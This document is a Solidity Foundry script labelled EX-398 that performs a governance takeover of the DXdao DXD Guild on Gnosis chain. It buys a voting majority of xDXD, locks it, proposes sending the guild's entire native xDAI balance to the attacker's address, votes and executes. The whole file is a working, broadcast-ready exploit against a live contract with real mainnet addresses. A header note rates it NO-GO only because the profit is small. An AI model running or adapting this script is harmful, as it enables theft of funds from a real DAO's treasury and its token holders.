// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// EX-398 — DXdao DXD Guild (SnapshotERC20Guild) governance takeover -> native xDAI drain.
// Chain: Gnosis (chain id 100). VERDICT: NO-GO (one-shot gross 2.0499853 xDAI < $5 GO threshold).
// Guarded broadcast script. Reads PRIVATE_KEY, STEP, PROPOSAL_ID from env; never prints the key.
// Required env confirmation: CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX398
//
// Steps:
//   open    -> wrap xDAI to WXDAI, buy totalLocked+1 wei xDXD on DXswap pair, approve vault, lockTokens
//   propose -> createProposal([attacker], [0x00000000], [guild.balance], 1, ...)
//   vote    -> setVote(PROPOSAL_ID, 1, votingPowerOf(attacker))
//   end     -> after >300s, endProposal(PROPOSAL_ID) sends guild native xDAI to attacker (EOA)

import "forge-std/Script.sol";

interface IERC20C {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWXDAIC is IERC20C {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IPairC {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IGuildC {
    function lockTokens(uint256) external;
    function createProposal(
        address[] calldata to,
        bytes[] calldata data,
        uint256[] calldata value,
        uint256 totalOptions,
        string calldata title,
        string calldata contentHash
    ) external returns (bytes32);
    function setVote(bytes32 proposalId, uint256 option, uint256 votingPower) external;
    function endProposal(bytes32 proposalId) external;
    function getTotalLocked() external view returns (uint256);
    function votingPowerOf(address) external view returns (uint256);
    function getTokenVault() external view returns (address);
    function getActiveProposalsNow() external view returns (uint256);
    function getMaxActiveProposals() external view returns (uint256);
    function getVotingPowerForProposalCreation() external view returns (uint256);
    function getProposalSnapshotId(bytes32 proposalId) external view returns (uint256);
    function getVotingPowerForProposalExecution(uint256 snapshotId) external view returns (uint256);
    function proposalsIds(uint256) external view returns (bytes32);
    function getProposalsIdsLength() external view returns (uint256);
}

contract Dxdao is Script {
    address constant GUILD = 0x99Fa013188d5f1dB6836Ee8805Ef37BE70ff10BE;
    address constant TOKEN = 0xb90D6bec20993Be5d72A5ab353343f7a0281f158;
    address constant WXDAI = 0xe91D153E0b41518A2Ce8Dd3D7944Fa863463a97d;
    address constant PAIR = 0xC0089390a8969330600bD9545897Dc8eb490Ef88;
    address constant VAULT = 0xcA85D6f8eDc4CEc0E92D3D4bE74aF569B5786eF6;
    uint256 constant CHAIN_ID = 100;

    function _requireConfirm() internal view {
        require(
            keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256(bytes("YES_I_UNDERSTAND_EX398")),
            "EX398: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX398"
        );
        require(block.chainid == CHAIN_ID, "EX398: wrong chain id");
    }

    function _quoteAmountIn(uint256 lockAmount, uint112 rToken, uint112 rWxdai) internal pure returns (uint256) {
        return (uint256(rWxdai) * lockAmount * 1000) / ((uint256(rToken) - lockAmount) * 997) + 1e6;
    }

    function run() external {
        _requireConfirm();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory step = vm.envOr("STEP", string("open"));

        if (keccak256(bytes(step)) == keccak256(bytes("open"))) {
            _open(pk, attacker);
        } else if (keccak256(bytes(step)) == keccak256(bytes("propose"))) {
            _propose(pk, attacker);
        } else if (keccak256(bytes(step)) == keccak256(bytes("vote"))) {
            _vote(pk, attacker);
        } else if (keccak256(bytes(step)) == keccak256(bytes("end"))) {
            _end(pk);
        } else {
            revert("EX398: STEP must be open|propose|vote|end");
        }
    }

    function _open(uint256 pk, address attacker) internal {
        uint256 totalLocked = IGuildC(GUILD).getTotalLocked();
        uint256 lockAmount = totalLocked + 1;
        require(lockAmount > totalLocked / 2, "EX398: lock below half");
        require(
            IGuildC(GUILD).getActiveProposalsNow() < IGuildC(GUILD).getMaxActiveProposals(),
            "EX398: max active proposals reached"
        );
        require(IPairC(PAIR).token0() == TOKEN && IPairC(PAIR).token1() == WXDAI, "EX398: pair tokens mismatch");
        (uint112 rToken, uint112 rWxdai, ) = IPairC(PAIR).getReserves();
        require(uint256(rToken) > lockAmount, "EX398: lock exceeds pair reserve");
        uint256 amountIn = _quoteAmountIn(lockAmount, rToken, rWxdai);
        require(attacker.balance >= amountIn, "EX398: insufficient xDAI for xDXD acquisition");

        vm.startBroadcast(pk);
        IWXDAIC(WXDAI).deposit{value: amountIn}();
        require(IERC20C(WXDAI).transfer(PAIR, amountIn), "EX398: WXDAI transfer failed");
        IPairC(PAIR).swap(lockAmount, 0, attacker, "");
        require(IERC20C(TOKEN).balanceOf(attacker) >= lockAmount, "EX398: xDXD not received");
        require(IERC20C(TOKEN).approve(VAULT, lockAmount), "EX398: approve failed");
        IGuildC(GUILD).lockTokens(lockAmount);
        vm.stopBroadcast();

        require(IGuildC(GUILD).votingPowerOf(attacker) >= IGuildC(GUILD).getVotingPowerForProposalCreation(), "EX398: voting power below creation threshold");
    }

    function _propose(uint256 pk, address attacker) internal {
        require(
            IGuildC(GUILD).getActiveProposalsNow() < IGuildC(GUILD).getMaxActiveProposals(),
            "EX398: max active proposals reached"
        );
        require(
            IGuildC(GUILD).votingPowerOf(attacker) >= IGuildC(GUILD).getVotingPowerForProposalCreation(),
            "EX398: voting power below creation threshold"
        );
        uint256 guildNative = GUILD.balance;
        require(guildNative > 0, "EX398: guild native balance is zero");
        address[] memory to = new address[](1);
        bytes[] memory data = new bytes[](1);
        uint256[] memory value = new uint256[](1);
        to[0] = attacker;
        data[0] = hex"00000000";
        value[0] = guildNative;

        vm.startBroadcast(pk);
        IGuildC(GUILD).createProposal(
            to,
            data,
            value,
            1,
            "DXdao guild takeover PoC",
            "ipfs://dxdao-snapshot-guild-poc"
        );
        vm.stopBroadcast();
    }

    function _vote(uint256 pk, address attacker) internal {
        bytes32 proposalId = vm.envBytes32("PROPOSAL_ID");
        uint256 votingPower = IGuildC(GUILD).votingPowerOf(attacker);
        require(votingPower > 0, "EX398: no voting power");
        vm.startBroadcast(pk);
        IGuildC(GUILD).setVote(proposalId, 1, votingPower);
        vm.stopBroadcast();
    }

    function _end(uint256 pk) internal {
        bytes32 proposalId = vm.envBytes32("PROPOSAL_ID");
        vm.startBroadcast(pk);
        IGuildC(GUILD).endProposal(proposalId);
        vm.stopBroadcast();
    }
}
